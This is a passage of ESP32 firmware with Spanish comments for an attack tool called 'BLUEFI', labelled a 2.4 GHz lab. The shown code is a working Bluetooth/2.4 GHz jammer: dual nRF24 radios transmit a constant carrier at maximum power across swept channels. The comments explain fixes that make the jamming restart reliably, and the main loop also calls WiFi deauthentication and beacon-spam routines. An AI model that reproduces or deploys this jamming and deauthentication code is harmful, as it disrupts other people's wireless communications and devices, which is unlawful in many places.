  if (radiosInitialized) {
    radioHSPI.setChannel(btChannel);
    radioVSPI.setChannel(btChannel);
  }
}

// --- CORRECCION: ahora si apaga la transmision de verdad, Y deja la PLL en
// un estado limpio para el PROXIMO ataque. ---
//
// Antes stopAllBt() solo ponia btJammingActive = false, lo cual detenia el
// barrido de canales (stepBtModeOne/Two dejaban de llamarse) pero las
// radios nRF24 seguian transmitiendo portadora constante en el ultimo canal
// donde quedaron, porque nunca se llamaba stopConstCarrier(). Esto hacia
// que el jamming nunca se apagara realmente hasta reiniciar el ESP32.
//
// FIX adicional (bug de sesion unica): stopConstCarrier() de la libreria
// RF24 limpia los bits CONT_WAVE/FORCE_PLL del registro RF_SETUP y RECIEN
// DESPUES baja CE — al reves de lo que pide el datasheet del nRF24L01 para
// salir limpio de onda continua (CE deberia bajarse primero). En varios
// clones nRF24 esto deja la maquina de estados de la PLL "pegada" en modo
// de onda continua aunque los registros digan que esta apagada: el primer
// startConstCarrier() de la sesion funciona porque la PLL arranca de un
// estado limpio (tras configRadio()), pero despues de un ciclo start->stop
// el siguiente startConstCarrier() ya no logra re-engancharla. Por eso el
// ataque 2 (o el 1) solo funcionaba una vez por sesion y hacia falta
// resetear el ESP32 fisicamente.
//
// Un power-cycle logico simple (powerDown + powerUp) saca al chip del
// atasco, pero lo deja a medio enganchar: el barrido vuelve a transmitir
// pero con menos potencia/mas ruidoso que la primera vez, en vez de
// portadora limpia a maxima potencia. En cambio, reconfigurar el radio por
// completo (el mismo begin() + todos los parametros que configRadio() hace
// al entrar a BT por primera vez) reescribe TODOS los registros relevantes,
// incluyendo el nivel de potencia (setPALevel(RF24_PA_MAX,...)), en vez de
// solo tocar el bit PWR_UP del registro CONFIG. Eso reproduce el estado
// real de "recien encendido" en cada 'stop', sin perder tiempo con un
// reset fisico del ESP32. Se llama en modo silencioso (quiet=true) para no
// repetir "[OK] ... listo." cada vez que se hace stop/arranca de nuevo.
void stopAllBt() {
  btJammingActive = false;
  if (radiosInitialized) {
    radioHSPI.stopConstCarrier();
    radioVSPI.stopConstCarrier();
    // Mismos delay(200) de asentamiento que usa initRadiosOnce() en el
    // arranque original, antes de cada reconfig. Sin estas pausas, el
    // reinicio queda "apurado" respecto al arranque real y podria dejar
    // el oscilador/PLL en un estado levemente menos estable, lo que
    // explicaria una pequeña diferencia de potencia remanente frente al
    // primerisimo arranque, aun con los registros logicamente iguales.
    delay(200);
    configRadio(radioHSPI, spiHSPI, "HSPI (Mod1)", true);
    delay(200);
    configRadio(radioVSPI, &SPI, "VSPI (Mod2)", true);
  }
}

void stepBtModeTwo() {
  if (btSweepFlag == 0) {
    if (btChannel + 2 <= 79) {
      btChannel += 2;
    } else {
      btSweepFlag = 1;
      btChannel -= 2;
    }
  } else {
    if (btChannel >= 4) {
      btChannel -= 2;
    } else {
      btSweepFlag = 0;
      btChannel += 2;
    }
  }
  setBothBtChannels(btChannel);
}

void stepBtModeOne() {
  static byte chOne = 0;
  setBothBtChannels(chOne);
  chOne++;
  if (chOne >= 15) {
    chOne = 0;
  }
}

void printBtMenu() {
  Serial.println("=== MENU CONTROL 2.4GHz / BT ===");
  Serial.println("  [1] Iniciar barrido MODO 1 (canales 0-14)");
  Serial.println("  [2] Iniciar barrido MODO 2 (canales 2-79, salto 2)");
  Serial.println("  [s] DETENER transmision (OFF)");
  Serial.println("  [r] Ver estado (TX/modo/canal) + tarjetas nRF24 (HSPI / VSPI)");
  Serial.println("  [z] Volver al menu principal (BT / WIFI)");
  Serial.println("  [m] Mostrar este menu");
  Serial.println("==================================");
}

void printBtStatus() {
  Serial.print("[ESTADO] Transmision BT/2.4GHz: ");
  Serial.println(btJammingActive ? "ACTIVA (JAMMING ON)" : "DETENIDA (IDLE / OFF)");
  Serial.print("[ESTADO] Modo seleccionado: ");
  Serial.println(btMode == 1 ? "MODO 1 (0-14)" : "MODO 2 (2-79)");
  Serial.print("[ESTADO] Canal actual: ");
  Serial.println(btChannel);
}

// Verifica si cada modulo nRF24 responde por SPI (isChipConnected lee un
// registro de solo-escritura/lectura conocido y compara, asi que si el chip
// no esta bien soldado o el bus esta mal cableado, devuelve false).
void printRadioStatus() {
  Serial.println("\n[ESTADO TARJETAS nRF24]");
  if (!radiosInitialized) {
    Serial.println("  Aviso: las radios aun no se han inicializado en esta sesion.");
    Serial.println("  Sal con 'z' y vuelve a entrar con 'b' para forzar la init.");
    return;
  }
  bool hspiOk = radioHSPI.isChipConnected();
  bool vspiOk = radioVSPI.isChipConnected();
  Serial.printf("  HSPI (Mod1) -> %s\n", hspiOk ? "OK (detectada y responde)" : "NO DETECTADA (revisar cableado/soldadura)");
  Serial.printf("  VSPI (Mod2) -> %s\n", vspiOk ? "OK (detectada y responde)" : "NO DETECTADA (revisar cableado/soldadura)");
}

// NOTA: el cambio de modo de consola (comando 'M' en el menu principal) ya
// NO esta disponible desde aqui a proposito -- ver la nota junto a 'M' en
// processMainMenuLine(). Dentro de BT, 'm'/'M' (ver el switch mas abajo)
// vuelve a ser SOLO "mostrar este menu". Para cambiar de modo hay que
// volver primero al menu principal con 'z'.
void processBtLine(String line) {
  line.trim();
  if (line.length() == 0) return;

  for (size_t i = 0; i < line.length(); i++) {
    char cmd = line.charAt(i);
    switch (cmd) {
      case 'z':
      case 'Z':
        stopAllBt();
        currentMainMode = MAIN_MENU_SELECT;
        Serial.println("\n>>> REGRESANDO AL MENU PRINCIPAL <<<");
        // Mismo criterio que en WIFI: se carga el menu principal normal,
        // no un texto reducido.
        printMenuSeparator();
        printMainMenu();
        return;
      case '1':
        // FIX (potencia inconsistente al apilar '1'/'2' sin 's' en medio):
        // startConstCarrier() de la libreria RF24 llama internamente a
        // toggleFeatures() CADA VEZ que se invoca (en nRF24L01+). Como
        // toggleFeatures() es un toggle de verdad, si se llama un numero
        // impar de veces sin pasar por un stop/reinit en medio, el
        // registro FEATURE queda en el estado contrario al esperado y el
        // truco interno de forzar 250kbps para la portadora continua no
        // se aplica igual -> barrido mas debil/ruidoso que la primera vez.
        // Por eso, si ya habia un barrido activo, lo detenemos y
        // reconfiguramos limpio (stopAllBt(), el mismo reinit completo
        // que usa 's') ANTES de arrancar el nuevo modo, en vez de apilar
        // un startConstCarrier() sobre otro ya en curso.
        if (btJammingActive) {
          stopAllBt();
        }
        btMode = 1;
        btJammingActive = true;
        // CORRECCION: la transmision solo arranca aqui, al elegir modo,
        // no automaticamente al inicializar las radios.
        if (radiosInitialized) {
          radioHSPI.startConstCarrier(RF24_PA_MAX, btChannel);
          radioVSPI.startConstCarrier(RF24_PA_MAX, btChannel);
        }
        Serial.println(">>> ACTIVO: Barrido BT/2.4GHz MODO 1 (canales 0-14) <<<");
        break;
      case '2':
        // Ver el comentario detallado junto al caso '1' de arriba: mismo
        // fix, para no apilar startConstCarrier() sobre un barrido ya activo.
        if (btJammingActive) {
          stopAllBt();
        }
        btMode = 2;
        btJammingActive = true;
        if (radiosInitialized) {
          radioHSPI.startConstCarrier(RF24_PA_MAX, btChannel);
          radioVSPI.startConstCarrier(RF24_PA_MAX, btChannel);
        }
        Serial.println(">>> ACTIVO: Barrido BT/2.4GHz MODO 2 (canales 2-79) <<<");
        break;
      case 's':
      case 'S':
        // CORRECCION: unificado con stopAllBt(), que ahora ademas de
        // detener la portadora constante hace un power-cycle logico de
        // los nRF24 para que el PROXIMO '1'/'2' vuelva a enganchar la PLL
        // (ver el comentario detallado sobre stopAllBt() mas arriba).
        stopAllBt();
        Serial.println(">>> DETENIDO: Barrido BT/2.4GHz APAGADO (OFF) <<<");
        break;
      case 'r':
      case 'R':
        // Unificado: ya no existe una tecla 'e' aparte para "ver estado".
        // printRadioStatus() imprime las tarjetas nRF24 (HSPI/VSPI), y
        // printBtStatus() (TX/modo/canal) se imprime de todas formas al
        // final de CUALQUIER comando BT (ver el bloque tras este for),
        // asi que 'r' sola ya deja en pantalla el estado completo:
        // tarjetas + TX + modo + canal.
        printRadioStatus();
        break;
      case 'm':
      case 'M':
        printMenuSeparator();
        printBtMenu();
        break;
      default:
        Serial.print("Comando desconocido: ");
        Serial.println(cmd);
        printMenuSeparator();
        printBtMenu();
        break;
    }
  }

  // FIX (barra de estado BT no se actualizaba sola): antes, printBtStatus()
  // solo se llamaba con 'e' o al entrar al menu BT por primera vez, asi que
  // el script Python (que solo cachea lo ultimo que recibio por [ESTADO])
  // se quedaba con el color/estado viejo hasta que pedias 'e' a mano. Ahora
  // se reimprime el estado al final de CUALQUIER comando BT (si seguimos
  // en modo BT, es decir que no se salio con 'z'), igual que ya hace
  // handleWifiCommand() con printWifiStatusLine() al final de cada comando
  // WIFI. Asi la barra de estado se actualiza sola en vivo tambien en BT.
  if (currentMainMode == MAIN_BT) {
    printBtStatus();
  }
}

void enterWifiMode() {
  stopAllBt();
  currentMainMode = MAIN_WIFI;
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(true);
  Serial.println("\n>>> MODO WIFI ACTIVADO <<<");
  if (!scriptMode) {
    printMenuSeparator();
    printWifiMenu();
  }
}

// NOTA (limpieza de salida): ya NO se llama a printRadioStatus() aqui. El
// estado de las tarjetas nRF24 (HSPI/VSPI) solo se imprime cuando el
// usuario lo pide explicitamente con 'r' -- antes salia siempre, sin
// pedirlo, apenas se entraba a BT, lo cual era ruido innecesario (para eso
// esta el comando dedicado). El script de Python no depende de que esto
// se imprima al entrar: solo cachea lo ultimo que recibe por el patron
// "HSPI (Mod1) -> OK/NO DETECTADA", asi que simplemente queda sin dato
// ("?") en su barra de estado hasta que se use 'r' una vez, sin romper nada.
void enterBtMode() {
  stopAllWifi();
  currentMainMode = MAIN_BT;
  Serial.println("\n>>> MODO BT / 2.4GHz ACTIVADO <<<");
  initRadiosOnce();
  if (!scriptMode) {
    printMenuSeparator();
    printBtMenu();
  }
  printBtStatus();
}

// Banner de identificacion de la herramienta + menu principal, UNIFICADOS
// en una sola funcion. Antes eran dos funciones (printBanner() +
// printMainMenu()) que siempre se llamaban juntas salvo en un caso: al
// volver con 'z' desde WIFI o BT solo se reimprimia el menu, sin el banner.
// Ahora SIEMPRE van pegados -- al arrancar (ver setup()), al pedir 'm'/'menu'
// en MAIN, y tambien al volver con 'z' -- asi el usuario ve de un vistazo
// que herramienta es (version, autor, GitHub) y que opciones tiene, sin
// tener que acordarse de pedir el banner aparte. El arte ASCII son los 6
// caracteres de "BLUEFI" en bloque (fuente estilo ANSI Shadow), escritos
// tal cual byte a byte en UTF-8 -- el ESP32 solo los manda por la UART sin
// tocarlos; se ven bien en cualquier terminal con soporte UTF-8 (Web
// Serial, Monitor Serie del IDE, la consola de Bluefi_console.py), que es
// el mismo requisito que ya tienen el resto de los caracteres de caja
// usados en los menus.
void printMainMenu() {
  Serial.println("██████╗ ██╗     ██╗   ██╗███████╗███████╗██╗");
  Serial.println("██╔══██╗██║     ██║   ██║██╔════╝██╔════╝██║");
  Serial.println("██████╔╝██║     ██║   ██║█████╗  █████╗  ██║");
  Serial.println("██╔══██╗██║     ██║   ██║██╔══╝  ██╔══╝  ██║");
  Serial.println("██████╔╝███████╗╚██████╔╝███████╗██║     ██║");
  Serial.println("╚═════╝ ╚══════╝ ╚═════╝ ╚══════╝╚═╝     ╚═╝");
  Serial.println("==========================================");
  Serial.println("   Version : 1.3");
  Serial.println("   Autor   : ncrosaki");
  Serial.println("   GitHub  : https://github.com/Ncrosaki");
  Serial.println("==========================================");
  Serial.println("      MENU PRINCIPAL - LAB 2.4 GHz");
  Serial.println("==========================================");
  Serial.println("  [w] Modo WIFI");
  Serial.println("  [b] Modo BT / 2.4GHz");
  Serial.println("  [m] Mostrar este menu");
  Serial.print("Selecciona opcion (w / b / m): ");
}

// FIX: antes, si el menu principal se perdia en el scroll (monitor
// conectado tarde, pantalla limpiada, etc.), la unica forma de volver a
// verlo era resetear el ESP32 -- el propio banner+menu solo se imprimen
// una vez en setup(). Ahora 'm'/'menu' lo reimprime a pedido, igual que ya
// hacen 'm'/'menu' dentro de WIFI y BT, sin tocar ningun estado ni pedir
// un reset fisico.
void processMainMenuLine(String line) {
  line.trim();
  if (line.length() == 0) return;
  String low = line;
  low.toLowerCase();
  if (low == "m" || low == "menu") {
    printMenuSeparator();
    printMainMenu();
    return;
  }
  char c = low.charAt(0);
  if (c == 'w') {
    enterWifiMode();
  } else if (c == 'b') {
    enterBtMode();
  } else {
    Serial.println("[AVISO] Elige 'w' para WIFI, 'b' para BT, o 'm' para ver este menu de nuevo.");
  }
}

void setup() {
  esp_bt_controller_deinit();
  WiFi.mode(WIFI_OFF);

  // SIEMPRE arranca a 115200 (ver la nota de diseño junto a currentBaud
  // mas arriba): es el baud universal que cualquier monitor serie o
  // consola web usa por defecto, asi que la pregunta del selector (o el
  // aviso de que ya hay un modo guardado) siempre se puede leer, sea cual
  // sea la herramienta que se conecte primero. Solo sube a 921600 cuando
  // corresponde (modo SCRIPT confirmado), para que el volcado de 'hex'
  // siga siendo rapido en ese caso.
  Serial.begin(115200);
  delay(800);

  // FIX: el bootloader de la ROM del ESP32 (no nuestro codigo, viene antes
  // de que setup() siquiera arranque) imprime su propio texto por la UART
  // al resetear (p.ej. "entry 0x400806b4"), y a veces deja bytes sueltos a
  // medio escribir justo cuando el monitor/consola recien se engancha al
  // puerto. Si el banner empieza pegado a eso, esos bytes caen encima de
  // sus primeros caracteres y lo rompen visualmente (se ve como basura +
  // el arte ASCII corrido). Dos saltos de linea en blanco ANTES del banner
  // empujan eso fuera, a su propia linea, sin tocar nada del contenido.
  Serial.println();
  Serial.println();

  // Siempre arranca NATIVO @ 115200 (scriptMode ya nace en false, ver su
  // declaracion). Ningun reset, reflasheo o corte de alimentacion puede
  // dejarlo "pegado" en 921600, porque ya no se guarda nada en NVS.
  printMainMenu();
}

void loop() {
  static String rxBuffer = "";
  while (Serial.available() > 0) {
    char c = Serial.read();
    if (c == '\n' || c == '\r') {
      if (rxBuffer.length() > 0) {
        // MEJORA: comando de identificacion. El script de Python lo manda
        // antes de confiar en un puerto serie detectado automaticamente,
        // para no conectarse "a ciegas" al primer puerto que encuentre
        // (por ejemplo si hay otro microcontrolador de otro proyecto
        // conectado y es el unico puerto visible). Se responde aqui,
        // ANTES del switch por modo, para que funcione sin importar si
        // estamos en el menu principal, en WIFI o en BT, y sin tocar
        // ningun estado ni variable del firmware.
        if (rxBuffer.equalsIgnoreCase("bluefi_id")) {
          // Compatibilidad hacia atras: sigue conteniendo "BLUEFI_ID_OK",
          // que es lo unico que revisaba un script viejo. Ya no existe el
          // estado PENDIENTE (no hay selector que contestar): el modo
          // reportado es siempre el que esta realmente activo ahora mismo.
          Serial.printf("BLUEFI_ID_OK %s\n", scriptMode ? "SCRIPT" : "NATIVO");
        } else if (rxBuffer.equalsIgnoreCase("script_on")) {
          // El script Python manda esto al conectarse. El ack se imprime
          // ANTES de subir el baud (con setConsoleBaud), para que el host,
          // que todavia esta escuchando al baud viejo, alcance a leerlo
          // antes de que la UART cambie de velocidad.
          scriptMode = true;
          Serial.println("[MODO] Activo: SCRIPT @ 921600 baud");
          setConsoleBaud(921600);
        } else if (rxBuffer.equalsIgnoreCase("script_off")) {
          // El script Python manda esto SIEMPRE al salir (q/exit/Ctrl-C o
          // incluso si crashea, ver el 'finally' del lado Python), para
          // que el ESP32 quede listo para Web Serial sin que nadie tenga
          // que acordarse de nada. Mismo orden: responder primero, bajar
          // el baud despues.
          scriptMode = false;
          Serial.println("[MODO] Activo: NATIVO @ 115200 baud");
          setConsoleBaud(115200);
        } else if (currentMainMode == MAIN_MENU_SELECT) {
          processMainMenuLine(rxBuffer);
        } else if (currentMainMode == MAIN_WIFI) {
          handleWifiCommand(rxBuffer);
        } else if (currentMainMode == MAIN_BT) {
          processBtLine(rxBuffer);
        }
        rxBuffer = "";
      }
    } else {
      rxBuffer += c;
    }
  }

  if (currentMainMode == MAIN_WIFI) {
    stepAutoScan();
    stepAutoList();
    if (deauthRunning && (millis() - lastDeauthMs >= deauthIntervalMs)) {
      lastDeauthMs = millis();
      sendOneDeauthStep();
    }
    if (beaconSpamRunning && (millis() - lastBeaconMs >= beaconIntervalMs)) {
      lastBeaconMs = millis();
      sendOneBeaconStep();
    }
  } else if (currentMainMode == MAIN_BT && btJammingActive) {
    if (btMode == 1) {
      stepBtModeOne();
    } else {
      stepBtModeTwo();
    }
  }
}